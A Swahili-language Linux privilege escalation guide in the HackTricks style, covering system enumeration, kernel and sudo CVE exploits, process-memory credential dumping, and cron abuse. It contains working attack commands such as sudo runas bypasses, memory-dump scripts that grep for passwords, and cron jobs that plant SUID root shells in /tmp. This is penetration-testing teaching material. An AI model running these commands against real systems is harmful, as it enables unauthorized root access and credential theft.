# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Kupandisha Haki za Mtumiaji katika Linux

{{#include ../../../banners/hacktricks-training.md}}

Kwa maelezo ya jumla zaidi na taratibu za kihistoria za uchunguzi, linganisha nyenzo za g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation na linux-private-i zilizoorodheshwa kwenye marejeleo.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Taarifa za Mfumo

### <span class="translation-source-anchor" id="os-info"></span>Taarifa za Mfumo wa Uendeshaji

Tuanze kupata maarifa kuhusu mfumo wa uendeshaji unaoendesha

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Njia

Ikiwa **una ruhusa za kuandika kwenye folda yoyote ndani ya kigezo cha `PATH`** , huenda ukaweza kuteka nyara baadhi ya maktaba au programu zinazotekelezeka:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Taarifa za Mazingira

Je, kuna taarifa muhimu, manenosiri au funguo za API katika vigezo vya mazingira?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Unyonyaji wa kernel

Angalia toleo la kernel na ikiwa kuna unyonyaji wowote unaoweza kutumiwa kupandisha haki za mtumiaji

[Sehemu ya Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) inakusanya visa vya kupandisha haki za mtumiaji katika mfumo wa ndani na viungo vya maelezo ya kina zaidi kuhusu kernel ya Linux katika Binary Exploitation. Thibitisha toleo la mfumo na usanidi ulioathiriwa kabla ya kujaribu kisa chochote.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Unaweza kupata orodha nzuri ya kernel zilizo hatarini na baadhi ya **unyonyaji uliokusanywa** hapa: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) na [unyonyaji wa exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Tovuti nyingine ambako unaweza kupata **unyonyaji uliokusanywa**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Ili kutoa matoleo yote ya kernel yaliyo hatarini kutoka kwenye tovuti hiyo, unaweza kufanya hivi:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Zana zinazoweza kusaidia kutafuta unyonyaji wa kernel ni:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (itekeleze NDANI YA mashine lengwa; hukagua tu unyonyaji wa kernel 2.x)

Daima **tafuta toleo la kernel kwenye Google**; huenda toleo lako la kernel limetajwa katika unyonyaji fulani, hivyo utahakikisha kuwa unyonyaji huo unafaa.

Mbinu za ziada za unyonyaji wa kernel:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Kupandisha Haki za Mtumiaji katika Linux - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Toleo la sudo

Kulingana na matoleo hatarishi ya sudo yanayoonekana katika:

```bash
searchsploit sudo
```

Unaweza kuangalia kama toleo la sudo linaathiriwa kwa kutumia grep hii.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

sudo ya upstream **1.9.14 hadi 1.9.17** huruhusu watumiaji wa ndani wasio na upendeleo kupata haki za root kupitia chaguo la `--chroot` wakati sudo inapopakia `/etc/nsswitch.conf` kutoka kwenye saraka inayodhibitiwa na mtumiaji; upstream ilirekebisha hili katika **1.9.17p1**. Kagua kila faili ya sudo inayotekelezeka yenye setuid ya root katika njia husika, kwa kuwa `sudo -V` huripoti faili ya binary iliyochaguliwa na `PATH` pekee. Vifurushi vya usambazaji vinaweza kujumuisha marekebisho ya zamani bila kubadilisha mfuatano wa toleo la upstream, kwa hivyo thibitisha pia hali ya kifurushi cha msambazaji. Tazama [ushauri wa mtunzaji wa sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Hii hapa [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) ya kutumia [athari hii ya kiusalama](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Kabla ya kuendesha unyonyaji, hakikisha kuwa toleo lako la `sudo` linaathiriwa na kwamba linaunga mkono kipengele cha `chroot`.  

Kwa maelezo zaidi, rejelea [ushauri wa awali kuhusu athari ya kiusalama](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Ukiukaji wa sheria za sudo za kuzingatia mashine (CVE-2025-32462)

sudo ya upstream **1.8.8 hadi 1.9.17** inaweza kutathmini sheria za sudoers zinazotegemea mashine kwa kutumia **jina la mashine lililotolewa na mtumiaji** kutoka `sudo -h <host>` badala ya **jina halisi la mashine**; upstream ilirekebisha hili katika **1.9.17p1**. Mtumiaji bado lazima awe na ingizo linalolingana katika sudoers kwenye mashine iliyochaguliwa. Kagua pia marekebisho ya msambazaji na faili mbadala za sudo, pamoja na sera ya ndani. Tazama [ushauri wa mtunzaji wa sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Toleo la sudo lililo hatarini
- Sheria za sudoers mahususi kwa mashine (mashine si jina la sasa la mashine wala `ALL`)

Mfano wa muundo wa sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Tumia kwa kudanganya jina la mashine linaloruhusiwa:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Ikiwa utatuzi wa jina lililochaguliwa unakwama, thibitisha jinsi jina hilo linavyotatuliwa kwenye mashine. Kuona tu jina kwenye kumbukumbu au faili ya usanidi hakumaanishi kuwa linaweza kutatuliwa, na kubadilisha `/etc/hosts` kwa kawaida huhitaji ruhusa za kuandika zenye upendeleo.

#### sudo < v1.8.28

Huu [ukwepaji wa UID ya Runas wa upstream](https://ubuntu.com/security/CVE-2019-14287) unahitaji sheria ya sudo inayotumika kuruhusu amri kutekelezwa kama watumiaji wa `ALL` huku root ikiwa imetengwa, kwa mfano `(ALL, !root) /bin/bash`. Mpigaji amri lazima pia aruhusiwe kutumia sheria hiyo, ikijumuisha masharti yoyote ya uthibitishaji. Kagua ushauri wa kifurushi kilichosakinishwa: wasambazaji walijumuisha marekebisho katika matoleo ambayo toleo lake la upstream linaloonyeshwa bado liko chini ya 1.8.28. Sheria ya `!root` au toleo la zamani pekee havithibitishi kuwepo kwa hatari. Usijaribu amri yenye upendeleo wakati wa uchunguzi usioingilia mfumo.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Uthibitishaji wa sahihi ya Dmesg umeshindwa

Angalia **kisanduku cha smasher2 cha HTB** kwa **mfano** wa jinsi athari hii ya udhaifu inavyoweza kutumiwa vibaya

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Uchunguzi zaidi wa mfumo

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Chunguza ulinzi unaowezekana

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Kutoroka kutoka kwenye Kontena

Ikiwa uko ndani ya kontena, anza na sehemu ifuatayo ya usalama wa kontena kisha uende kwenye kurasa za matumizi mabaya zinazohusu mazingira mahususi ya utekelezaji:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Hifadhi

Angalia **kilichowekwa na kuondolewa kwenye mfumo wa faili**, mahali pake na sababu yake. Ikiwa kitu chochote kimeondolewa, unaweza kujaribu kukiweka tena na kutafuta taarifa za faragha

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Programu muhimu

Chunguza programu za mfumo zinazoweza kutumika

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Pia, angalia kama **kuna mkusanyaji wowote uliosakinishwa**. Hili ni muhimu ikiwa unahitaji kutumia utumiaji wa mwanya wa kernel, kwa kuwa inashauriwa kuutengeneza kwenye mashine utakayoitumia (au kwenye mashine inayofanana nayo)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Programu Zilizosakinishwa Zenye Udhaifu

Angalia **matoleo ya vifurushi na huduma zilizosakinishwa**. Huenda kuna toleo la zamani la Nagios (kwa mfano) linaloweza kutumiwa vibaya ili kuongeza mapendeleo…\
Inashauriwa kuangalia mwenyewe matoleo ya programu zilizosakinishwa zinazotia shaka zaidi.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Ikiwa una ufikiaji wa SSH kwenye mashine, unaweza pia kutumia **openVAS** kuangalia programu zilizopitwa na wakati na zilizo hatarini zilizosakinishwa kwenye mashine.

> [!NOTE] > _Kumbuka kuwa amri hizi zitaonyesha taarifa nyingi ambazo nyingi hazitakuwa na manufaa; kwa hivyo, inashauriwa kutumia programu kama OpenVAS au zinazofanana nayo ambazo zitakagua kama toleo lolote la programu iliyosakinishwa linaweza kushambuliwa kwa kutumia matumizi mabaya ya udhaifu yanayojulikana_

## <span class="translation-source-anchor" id="processes"></span>Michakato

Angalia **ni michakato gani** inayoendeshwa na uhakikishe kama kuna mchakato wowote una **mapendeleo zaidi ya inavyopaswa** (huenda Tomcat inaendeshwa na root?)

```bash
ps aux
ps -ef
top -n 1
```

Kagua kila mara kama kuna [**vitatuzi vya electron/cef/chromium** vinavyoendeshwa; unaweza kuvitumia vibaya ili kuongeza mapendeleo](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** huzitambua kwa kuangalia kigezo cha `--inspect` kwenye mstari wa amri wa mchakato.\
Pia **angalia ruhusa zako juu ya programu za michakato**; huenda ukaweza kubadilisha za mtu mwingine.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Minyororo ya mzazi na mtoto kati ya watumiaji tofauti

Mchakato mtoto unaoendeshwa na **mtumiaji tofauti** na mzazi wake si lazima uwe hasidi, lakini ni **ishara muhimu ya uchunguzi wa awali**. Baadhi ya mabadiliko haya yanatarajiwa (`root` kuzindua mtumiaji wa huduma, wasimamizi wa kuingia kuunda michakato ya vipindi), lakini minyororo isiyo ya kawaida inaweza kufichua vifungashio, visaidizi vya utatuzi, mbinu za kudumisha ufikiaji au mipaka dhaifu ya uaminifu wa wakati wa utekelezaji.

Ukaguzi wa haraka:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Ukipata mnyororo unaotia shaka, kagua mstari wa amri wa mzazi na faili zote zinazoathiri tabia yake (`config`, `EnvironmentFile`, hati saidizi, saraka ya kufanya kazi, hoja zinazoweza kuandikwa). Katika njia kadhaa halisi za kupata ruhusa za juu, mchakato mtoto wenyewe haukuweza kuandikwa, lakini **usanidi unaodhibitiwa na mzazi** au mnyororo wa hati saidizi uliweza.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Programu zinazotekelezeka zilizofutwa na faili zilizo wazi lakini zimefutwa

Mabaki ya wakati wa utekelezaji mara nyingi bado yanaweza kufikiwa **baada ya kufutwa**. Hili linafaa kwa kupata ruhusa za juu na pia kurejesha ushahidi kutoka kwa mchakato ambao tayari umefungua faili nyeti.

Angalia programu zinazotekelezeka zilizofutwa:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Ikiwa `/proc/<PID>/exe` inaonyesha `(deleted)`, mchakato bado unaendesha taswira ya zamani ya programu kutoka kwenye kumbukumbu. Hii ni ishara thabiti ya kuchunguza, kwa sababu:

- programu iliyofutwa inaweza kuwa na mifuatano ya maandishi au vitambulisho vya kuingia vinavyovutia
- mchakato unaoendelea unaweza bado kufichua vielezi vya faili vinavyofaa
- programu ya upendeleo wa juu iliyofutwa inaweza kuashiria kuchezea mfumo hivi karibuni au jaribio la kufuta dalili

Kusanya faili zilizofutwa lakini zilizo wazi katika mfumo mzima:

```bash
lsof +L1
```

Ukipata kielezi kinachokuvutia, kirejeshe moja kwa moja:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Hili linafaa hasa pale ambapo mchakato bado umefungua siri, hati, nakala ya hifadhidata au faili ya bendera iliyofutwa.

### <span class="translation-source-anchor" id="process-monitoring"></span>Ufuatiliaji wa michakato

Unaweza kutumia zana kama [**pspy**](https://github.com/DominicBreuker/pspy) kufuatilia michakato. Hili linaweza kusaidia sana kutambua michakato iliyo katika hatari inayotekelezwa mara kwa mara au pale ambapo masharti fulani yametimizwa.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon ya Linux chini ya sudo

[ProcMon ya Linux](https://github.com/microsoft/ProcMon-for-Linux) inaweza kufuatilia michakato na miito ya mfumo iliyochaguliwa na kuhifadhi rekodi ya SQLite. Ikiwa `sudo -l` inaruhusu amri ya `procmon` isiyo na vizuizi na yenye uwezo wa root, fikiria kama inaweza kufuatilia ingizo au matokeo ya mchakato wa mtumiaji mwingine. Ruhusa hiyo ni kidokezo cha ukaguzi tu: usaidizi wa kifuatiliaji, sera inayotumika, na shughuli za mchakato unaofaa vyote ni muhimu. Faili za ufuatiliaji zinaweza kuwa na siri, kwa hiyo kagua kwa makini data iliyotolewa kwa idhini na uepuke kukusanya data ya michakato isiyohusika.

### <span class="translation-source-anchor" id="process-memory"></span>Kumbukumbu ya mchakato

Baadhi ya huduma za seva huhifadhi **vitambulisho vya kuingia kwa maandishi wazi ndani ya kumbukumbu**.\
Kwa kawaida utahitaji **ruhusa za root** ili kusoma kumbukumbu ya michakato ya watumiaji wengine; kwa hiyo, hii huwa na manufaa zaidi ikiwa tayari una ruhusa za root na ungependa kugundua vitambulisho zaidi.\
Hata hivyo, kumbuka kwamba **kama mtumiaji wa kawaida unaweza kusoma kumbukumbu ya michakato unayomiliki**.

> [!WARNING]
> Kumbuka kwamba siku hizi mashine nyingi **haziruhusu ptrace kwa chaguomsingi** , kumaanisha kwamba huwezi kutupa kumbukumbu ya michakato mingine ya mtumiaji wako asiye na mapendeleo.
>
> Faili _**/proc/sys/kernel/yama/ptrace_scope**_ hudhibiti ufikivu wa ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: Michakato yote inaweza kutatuliwa hitilafu, mradi tu iwe na UID sawa. Hii ndiyo njia ya kawaida ambayo ptrace imekuwa ikifanya kazi.
> - **kernel.yama.ptrace_scope = 1**: Mchakato mzazi pekee ndio unaoweza kutatuliwa hitilafu.
> - **kernel.yama.ptrace_scope = 2**: Wasimamizi pekee wanaweza kutumia ptrace, kwa kuwa inahitaji uwezo wa CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: Hakuna mchakato unaoweza kufuatiliwa kwa ptrace. Hali hii ikiwekwa, ni lazima kuwasha upya mfumo ili kuwezesha ptrace tena.

Mchakato wenye UID sawa unaofungua kwa muda mfupi hifadhi ya nywila unaweza kuwa mpaka tofauti wa vitambulisho vya kuingia. Ufuatiliaji unaporuhusiwa, mchakato unaoendelea na unaoweza kutupwa kumbukumbu unaweza kufichua nywila ya hifadhi kupitia miito yake ya mfumo ya ingizo au kumbukumbu, ingawa faili ya hifadhi iliyosimbwa kwa njia fiche yenyewe hubaki imelindwa. `ptrace_scope=0` ni sharti moja tu: vitambulisho vinavyolingana, uwezekano wa kutupa kumbukumbu ya mchakato lengwa, moduli nyingine za usalama za Linux, na muda wa uhai wa mchakato pia ni muhimu. Kuingia kwa kutumia akaunti ya root ya Unix kwa kutumia ingizo la hifadhi kunahitaji ukaguzi tofauti wa matumizi upya ya vitambulisho. Uhesabuji wa kawaida unapaswa kuripoti sera na michakato au njia za hifadhi zinazoweza kuhusika, si kunasa ingizo wala kuchapisha siri. Tazama [nyaraka za Yama za kernel](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) na [ukaguzi wa ufikiaji wa ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Ikiwa unaweza kufikia kumbukumbu ya huduma ya FTP (kwa mfano), unaweza kupata Heap na kutafuta vitambulisho vyake vya kuingia ndani yake.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Hati ya GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps na /proc/$pid/mem

Kwa kitambulisho fulani cha mchakato, **maps huonyesha jinsi kumbukumbu ilivyopangwa ndani ya nafasi ya anwani pepe ya mchakato huo** ; pia huonyesha **ruhusa za kila eneo lililopangwa**. Faili pepe ya **mem** **hufichua kumbukumbu yenyewe ya mchakato**. Kutoka kwenye faili ya **maps** tunajua ni **maeneo gani ya kumbukumbu yanayosomeka** na nafasi zake za kuanzia. Tunatumia maelezo haya **kutafuta nafasi husika katika faili ya mem na kutupa maeneo yote yanayosomeka** kwenye faili.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` hutoa ufikiaji wa kumbukumbu **halisi** ya mfumo, si kumbukumbu pepe. Nafasi ya anwani pepe ya kernel inaweza kufikiwa kwa kutumia /dev/kmem.\
Kwa kawaida, `/dev/mem` inaweza kusomwa na **root** na kikundi cha **kmem** pekee.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump ya Linux

ProcDump ni toleo lililobuniwa upya kwa Linux la zana maarufu ya ProcDump kutoka kwenye mkusanyiko wa zana za Sysinternals za Windows. Ipate katika [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Zana

Ili kutupa kumbukumbu ya mchakato, unaweza kutumia:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Unaweza kuondoa mwenyewe sharti la kuwa root na kutupa kumbukumbu ya mchakato unaomilikiwa nawe
- Hati A.5 kutoka [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (inahitajika kuwa root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Vitambulisho kutoka kwenye Kumbukumbu ya Mchakato

#### <span class="translation-source-anchor" id="manual-example"></span>Mfano wa mikono

Ukigundua kuwa mchakato wa uthibitishaji unaendeshwa:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Unaweza kutupa kumbukumbu ya mchakato (tazama sehemu zilizotangulia ili kupata njia mbalimbali za kutupa kumbukumbu ya mchakato) na kutafuta vitambulisho ndani ya kumbukumbu hiyo:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Zana [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) **huiba vitambulisho vilivyo katika maandishi ya kawaida kutoka kwenye kumbukumbu** na kutoka kwenye baadhi ya **faili zinazojulikana**. Inahitaji ruhusa za root ili ifanye kazi ipasavyo.

| Kipengele                                           | Jina la Mchakato         |
| ------------------------------------------------- | -------------------- |
| Nenosiri la GDM (Eneo-kazi la Kali, Eneo-kazi la Debian)       | gdm-password         |
| Pete ya Funguo ya Gnome (Eneo-kazi la Ubuntu, Eneo-kazi la ArchLinux) | gnome-keyring-daemon |
| LightDM (Eneo-kazi la Ubuntu)                          | lightdm              |
| VSFTPd (Miunganisho ya FTP Inayotumika)                   | vsftpd               |
| Apache2 (Vipindi Amilifu vya Uthibitishaji wa Msingi wa HTTP)         | apache2              |
| OpenSSH (Vipindi Amilifu vya SSH - Matumizi ya Sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Regex za utafutaji/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Kazi zilizopangwa/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Kiolesura cha Crontab (alseambusher) kinachoendeshwa kama root – upandishaji wa marupurupu kupitia kipanga ratiba cha wavuti

Ikiwa paneli ya wavuti ya “Crontab UI” (alseambusher/crontab-ui) inaendeshwa kama root na imefungwa kwa loopback pekee, bado unaweza kuifikia kupitia usambazaji wa mlango wa ndani wa SSH na kuunda kazi yenye marupurupu ya juu ili kupandisha marupurupu.<sup>[[1]](#references)[[4]](#references)</sup>

Mlolongo wa kawaida
- Gundua mlango unaopatikana kwa loopback pekee (kwa mfano, 127.0.0.1:8000) na eneo la Basic Auth kupitia `ss -ntlp` / `curl -v localhost:8000`
- Tafuta vitambulisho vya kuingia kwenye faili na hati za uendeshaji:
  - Hifadhi rudufu/hati zenye `zip -P <password>`
  - Kitengo cha systemd kinachofichua `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Sanidi handaki na uingie:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Unda kazi yenye marupurupu ya juu na uiendeshe mara moja (huweka ganda la SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Itumie:
```bash
/tmp/rootshell -p   # root shell
```

Kuimarisha usalama
- Usiendeshe Crontab UI kama root; itenge kwa mtumiaji maalum na ruhusa za kiwango cha chini
- Funga kwenye localhost na uzuie ufikiaji zaidi kwa ngome ya mtandao/VPN; usitumie tena nywila
- Epuka kupachika siri kwenye faili za unit; tumia hifadhi za siri au EnvironmentFile inayoweza kusomwa na root pekee
- Washa ukaguzi/uwekaji wa kumbukumbu kwa utekelezaji wa kazi unaoanzishwa unapohitajika

Angalia kama kuna kazi yoyote iliyopangwa iliyo hatarini. Huenda unaweza kutumia script inayoendeshwa na root (udhaifu wa wildcard? unaweza kurekebisha faili zinazotumiwa na root? kutumia viungo vya ishara? kuunda faili mahususi kwenye saraka inayotumiwa na root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Ikiwa `run-parts` inatumika, angalia ni majina yapi yatatekelezwa kweli:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Hii huepusha matokeo chanya ya uongo. Saraka ya vipindi inayoweza kuandikwa ina manufaa tu ikiwa jina la faili la mzigo wako linalingana na kanuni za `run-parts` za mfumo husika.

### <span class="translation-source-anchor" id="cron-path"></span>Njia ya Cron

Kwa mfano, ndani ya _/etc/crontab_ unaweza kupata PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Angalia kuwa mtumiaji "user" ana ruhusa ya kuandika katika /home/user_)

Ikiwa ndani ya crontab hii mtumiaji root atajaribu kutekeleza amri au hati fulani bila kuweka njia. Kwa mfano: _\* \* \* \* root overwrite.sh_\
Kisha unaweza kupata ganda la root kwa kutumia:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron inayotumia hati yenye kadi-mwitu (udungaji wa kadi-mwitu)

Ikiwa hati ya amri inaendeshwa na root na ina “\*” ndani ya amri, unaweza kutumia hili kusababisha mambo yasiyotarajiwa (kama vile kupandisha haki za ufikiaji). Mfano:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Kama kadi-mwitu imetanguliwa na njia kama** _**/some/path/\***_ **, haiko hatarini (hata** _./\*_ **haiko hatarini).**

Soma ukurasa ufuatao kwa mbinu zaidi za kutumia vibaya kadi-mwitu:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Uingizaji wa upanuzi wa hesabu wa Bash katika vichanganuzi vya kumbukumbu za cron

